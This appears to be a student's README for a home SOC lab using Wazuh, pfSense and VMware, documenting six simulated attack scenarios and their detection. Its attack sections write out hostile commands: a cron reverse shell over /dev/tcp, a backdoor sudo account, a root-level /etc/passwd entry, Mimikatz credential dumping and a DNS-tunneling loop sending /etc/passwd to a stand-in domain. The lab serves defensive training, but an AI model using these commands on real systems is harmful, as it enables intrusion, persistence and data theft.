# SOC / SIEM Lab — Wazuh + pfSense + VMware

> **Personal Project — Bachelor's Degree in Cybersecurity | Sriram**
>
> Full SOC lab deployed on VMware Workstation Pro 17 simulating 6 attack scenarios covering the complete Kill Chain, with real-time detection, automated active response, and incident reporting.

---

## Legal Disclaimer

> All attacks simulated in this project are performed **ONLY** on personal virtual machines in a network completely isolated from the Internet and any corporate network.
> These techniques must **NEVER** be reproduced on systems you do not own.
> Any unauthorized attack is a criminal offense.

---

## Table of Contents

- [Lab Architecture](#-lab-architecture)
- [Technologies](#-technologies)
- [Virtual Machines](#-virtual-machines)
- [Deployment](#-deployment)
- [Attack Scenarios](#-attack-scenarios)
- [SOC Results](#-soc-results)
- [Custom Wazuh Configuration](#-custom-wazuh-configuration)
- [Incident Report](#-incident-report)

---

## Lab Architecture

```
                    ┌─────────────────────────────────────────────┐
                    │          Internet (VMnet8 — NAT)            │
                    └──────────────────┬──────────────────────────┘
                                       │ WAN (DHCP)
                          ┌────────────▼────────────┐
                          │      VM-PFSENSE          │
                          │   pfSense CE 2.7.2       │
                          │   192.168.50.1 (LAN)     │
                          └────────────┬─────────────┘
                                       │ LAN Segment SOC_LAN — 192.168.50.0/24
          ┌────────────────────────────┼────────────────────────────┐
          │                            │                            │
┌─────────▼──────────┐    ┌────────────▼────────────┐   ┌──────────▼──────────┐
│    VM-WAZUH        │    │      VM-KALI             │   │   VM-WINDOWS        │
│  Wazuh 4.12.0      │    │  Kali Linux 2025.4       │   │  Windows 10 Pro     │
│  192.168.50.10     │◄───│  192.168.50.20           │──►│  192.168.50.30      │
│  SIEM + Dashboard  │    │  Attack machine          │   │  + Sysmon           │
└────────────────────┘    └──────────────────────────┘   └─────────────────────┘
          ▲                            │
          │ Agents TCP 1514            │
          │ Syslog UDP 514             ▼
┌─────────┴──────────────────────────────────────────┐
│              VM-UBUNTU-TARGET                        │
│         Ubuntu Desktop 24.04 + DVWA                  │
│                192.168.50.40                          │
└───────────────────────────────────────────────────────┘
```

| Network | Type | IP Range | Purpose |
|---------|------|----------|---------|
| VMnet8 | NAT | DHCP | pfSense WAN — Internet access |
| LAN Segment SOC_LAN | Isolated | 192.168.50.0/24 | Internal network — all VMs |

![VMnet5 SOC_LAN Configuration](screenshots/01_vmnet5_soclan.png)

---

## Technologies

| Category | Tool | Version |
|----------|------|---------|
| Hypervisor | VMware Workstation Pro | 17 |
| Firewall | pfSense CE | 2.7.2 |
| SIEM | Wazuh | 4.12.0 |
| SIEM OS | Ubuntu Server | 24.04 LTS |
| Attack Machine | Kali Linux | 2025.4 |
| Windows Target | Windows 10 Pro | Evaluation |
| Linux Target | Ubuntu Desktop | 24.04 |
| Windows Monitoring | Sysmon (Sysinternals) | 15.15 |
| Network Scanner | nmap | 7.95 |
| Brute Force | Hydra | 9.6 |
| Web Scanner | Nikto | 2.5.0 |
| SQL Injection | SQLMap | 1.9.11 |
| Credential Dumping | Mimikatz | 2.2.0 |
| Exploit Framework | Metasploit | 6.4 |

---

## Virtual Machines

| VM | Role | OS | CPU | RAM | IP |
|----|------|----|-----|-----|----|
| VM-PFSENSE | Firewall + Syslog source | pfSense CE 2.7.2 | 1 | 1 GB | 192.168.50.1 |
| VM-WAZUH | SIEM Manager + Dashboard | Ubuntu Server 24.04 | 2 | 6 GB | 192.168.50.10 |
| VM-KALI | Attack machine | Kali Linux 2025.4 | 2 | 4 GB | 192.168.50.20 |
| VM-WINDOWS | Windows target + Sysmon | Windows 10 Pro | 2 | 4 GB | 192.168.50.30 |
| VM-UBUNTU-TARGET | Linux target + DVWA | Ubuntu Desktop 24.04 | 2 | 2 GB | 192.168.50.40 |

---

## Deployment

### 1. pfSense — Firewall

**Console setup — Interface assignment and LAN IP**

![pfSense Console](screenshots/02_pfsense_console.png)

**Web UI — LAN firewall rules and Syslog to Wazuh**

![pfSense Firewall Rule](screenshots/05_pfsense_firewall_rule.png)

![Syslog Config](screenshots/04_pfsense_syslog.png)

---

### 2. Wazuh SIEM

**All-in-one installation**

```bash
curl -sO https://packages.wazuh.com/4.7/wazuh-install.sh
sudo bash wazuh-install.sh -a -i
```

![Wazuh Install](screenshots/06_wazuh_install.png)

![Wazuh Install Done](screenshots/07_wazuh_install_done.png)

**Port verification — all 5 ports listening**

![Wazuh Ports](screenshots/08_wazuh_ports.png)

**Dashboard — `https://192.168.50.10`**

![Wazuh Login](screenshots/09_wazuh_login.png)

![Wazuh Dashboard](screenshots/10_wazuh_dashboard.png)

---

### 3. Wazuh Agents

**Kali Linux agent**

```bash
sudo WAZUH_MANAGER='192.168.50.10' WAZUH_AGENT_NAME='kali-attacker' \
  dpkg -i wazuh-agent_4.12.0-1_amd64.deb
sudo systemctl enable --now wazuh-agent
```

![Agent Kali Active](screenshots/11_agent_kali_active.png)

**Windows agent + Sysmon**

```powershell
C:\Sysmon\Sysmon64.exe -accepteula -i C:\sysmon-config.xml
```

![Sysmon Install](screenshots/13_sysmon_install.png)

![ossec.conf Sysmon](screenshots/14_ossec_conf_sysmon.png)

**All agents active in Dashboard**

![Agents Dashboard](screenshots/12_agents_dashboard.png)

---

## Attack Scenarios

### Scenario 1 — Network Reconnaissance (nmap)

**MITRE ATT&CK: T1046 — Network Service Discovery**

```bash
sudo nmap -sn 192.168.50.0/24
sudo nmap -sV -p 22,80,443,1514 192.168.50.10
sudo nmap -A -T4 192.168.50.0/24
sudo nmap --script=vuln 192.168.50.40
```

![nmap Results](screenshots/15_scenario1_nmap.png)

![Wazuh Alerts nmap](screenshots/16_scenario1_wazuh_alerts.png)

| Wazuh Rule | Level | Description |
|------------|-------|-------------|
| 5402 | 3 | sudo nmap traced on kali-attacker |
| 100100 | 5 | pfSense: blocked connections via Syslog |
| 100101 | **10** | pfSense: port scan — 30+ blocks in 60s |

---

### Scenario 2 — SSH Brute Force (Hydra)

**MITRE ATT&CK: T1110.001 — Password Guessing**

```bash
hydra -L /tmp/users.txt -P /tmp/passwords.txt ssh://192.168.50.10 -t 4 -V -f
```

![Hydra Attack](screenshots/17_scenario2_hydra.png)

![Brute Force Alert](screenshots/18_scenario2_bruteforce_alert.png)

| Rule | Level | Description | Action |
|------|-------|-------------|--------|
| 5760 | 5 | SSH authentication failed | Monitor |
| 5712 | 8 | Multiple SSH login failures | Alert L1 |
| **5763** | **10** | **SSH Brute Force confirmed** | **Auto-block + Escalate L2** |

> **Active Response**: IP 192.168.50.20 automatically blocked via `iptables DROP` for 600 seconds.

---

### Scenario 3 — Web Exploitation (Nikto + SQLMap)

**MITRE ATT&CK: T1190 — Exploit Public-Facing Application**

![DVWA Login](screenshots/19_scenario3_dvwa.png)

**Nikto — 16 vulnerabilities in 13 seconds**

![Nikto Scan](screenshots/20_scenario3_nikto.png)

**SQLMap — Full database dumped**

![SQLMap Attack](screenshots/21_scenario3_sqlmap.png)

![DB Dump](screenshots/22_scenario3_db_dump.png)

| Username | MD5 Hash | Cracked Password |
|----------|----------|-----------------|
| admin | 5f4dcc3b... | `password` |
| gordonb | e99a18c4... | `abc123` |
| 1337 | 8d3533d7... | `charley` |
| pablo | 0d107d09... | `letmein` |
| smithy | 5f4dcc3b... | `password` |

---

### Scenario 4 — Persistence & Backdoor

**MITRE ATT&CK: T1053.003 (Cron) + T1136 (Create Account)**

```bash
# Malicious cron job — reverse shell every 5 minutes
(crontab -l 2>/dev/null; echo '*/5 * * * * bash -i >& /dev/tcp/192.168.50.20/4444 0>&1') | crontab -

# Backdoor account with sudo
sudo useradd -m -s /bin/bash backdoor-user
sudo usermod -aG sudo backdoor-user

# /etc/passwd tampering
sudo sh -c 'echo "nobody:x:0:0:root:/root:/bin/bash" >> /etc/passwd'
```

**Wazuh FIM Detection**

![Backdoor Alert](screenshots/23_scenario4_backdoor_alert.png)

![Cron Alert](screenshots/24_scenario4_cron_alert.png)

| Rule | Level | Description |
|------|-------|-------------|
| 550 | 7 | /etc/passwd modified (FIM) |
| 5902 | 8 | New account created: backdoor-user |
| 5905 | 8 | backdoor-user added to sudo group |
| Crontab | **8** | **Root's crontab entry changed** |

---

### Scenario 5 — Lateral Movement (Mimikatz)

**MITRE ATT&CK: T1550.002 (Pass-the-Hash) + T1003.001 (LSASS Dump)**

```
privilege::debug
sekurlsa::logonpasswords   → NTLM Hash SOC-User
lsadump::sam               → NTLM Hash Administrator
```

**Wazuh + Sysmon — Level 15 MAXIMUM alert**

![Mimikatz Alerts](screenshots/25_scenario5_mimikatz_alerts.png)

![Level 15 Alert](screenshots/26_scenario5_level15.png)

| Rule | Level | Description |
|------|-------|-------------|
| 92203 | 6 | mimikatz.exe created by PowerShell |
| **Level 15** | **15** | **Executable dropped in malware folder** |
| Level 10 | 10 | Base64-like pattern in registry key |

---

### Scenario 6 — DNS Tunneling Exfiltration

**MITRE ATT&CK: T1048.003 — Exfiltration Over Alternative Protocol (DNS)**

```bash
DATA=$(cat /etc/passwd | base64 | tr '+/=' '---')
for chunk in $(echo $DATA | fold -w 50); do
    nslookup $chunk.evil-domain.com 192.168.50.1 &>/dev/null
    sleep 0.3
done
```

![DNS Tunneling](screenshots/27_scenario6_dns_tunnel.png)

| Indicator | Normal | Observed (Suspicious) |
|-----------|--------|----------------------|
| Subdomain length | < 20 chars | **> 40 chars (base64 encoded)** |
| DNS server | 8.8.8.8 | **192.168.50.1 (internal)** |
| Responses | Valid IP | **NXDomain every time** |
| Frequency | < 10 req/min | **Dozens in seconds** |

---

## SOC Results

**Final dashboard — 4,290 alerts across all 6 scenarios**

![Dashboard Final](screenshots/28_dashboard_final.png)

![Critical Alerts](screenshots/29_alerts_critical.png)

| Metric | Value |
|--------|-------|
| **Total alerts** | **4,290** |
| Critical alerts (level 12+) | 5 |
| **Level 15 MAXIMUM alerts** | **3 × Mimikatz** |
| Authentication failures | 47 |
| Authentication successes | 247 |

### Complete Kill Chain Timeline

| UTC Time | Phase | MITRE | Tool | Detected |
|----------|-------|-------|------|---------|
| 09:20 | Reconnaissance | T1046 | nmap | sudo logs |
| 09:31 | Credential Access | T1110.001 | Hydra | Rule 5763 — IP blocked |
| 09:35 | Initial Access | T1190 | SQLMap + Nikto | Apache logs |
| 09:41 | Persistence | T1053 + T1136 | crontab + useradd | FIM level 8 |
| 09:58 | Defense Evasion | T1562.001 | Disable Defender | Event Log |
| 10:01 | Credential Dump | T1003.001 | Mimikatz | Sysmon level 15 |
| 10:24 | Lateral Movement | T1550.002 | Pass-the-Hash | Event 4648 |
| 10:31 | Exfiltration | T1048.003 | DNS Tunneling | tcpdump |

---

## Custom Wazuh Configuration

Files are in the `config/` folder:

| File | Description |
|------|-------------|
| `local_decoder.xml` | Custom pfSense filterlog decoders |
| `local_rules.xml` | Custom rules: pfSense firewall, brute force, persistence, DNS tunneling |
| `active_response.conf` | Active Response + FIM configuration snippets |

---

## Incident Report

- Full attack timeline
- IOC table (Indicators of Compromise)
- MITRE ATT&CK mapping — 13 techniques, 8 tactics
- Containment actions
- 16 prioritized remediation recommendations (P1 → P4)

---

## Repository Structure

```
SOC-Lab-Wazuh-pfSense/
├── README.md
├── .gitignore
├── config/
│   ├── local_rules.xml
│   ├── local_decoder.xml
│   └── active_response.conf
└── screenshots/
    ├── 01_vmnet5_soclan.png
    ├── ...
    └── 29_alerts_critical.png
```

---

## Author

**Sriram** — Bachelor's Degree in Cybersecurity — Personal Project — March 2026

---

*Fully isolated environment — Educational purposes only*
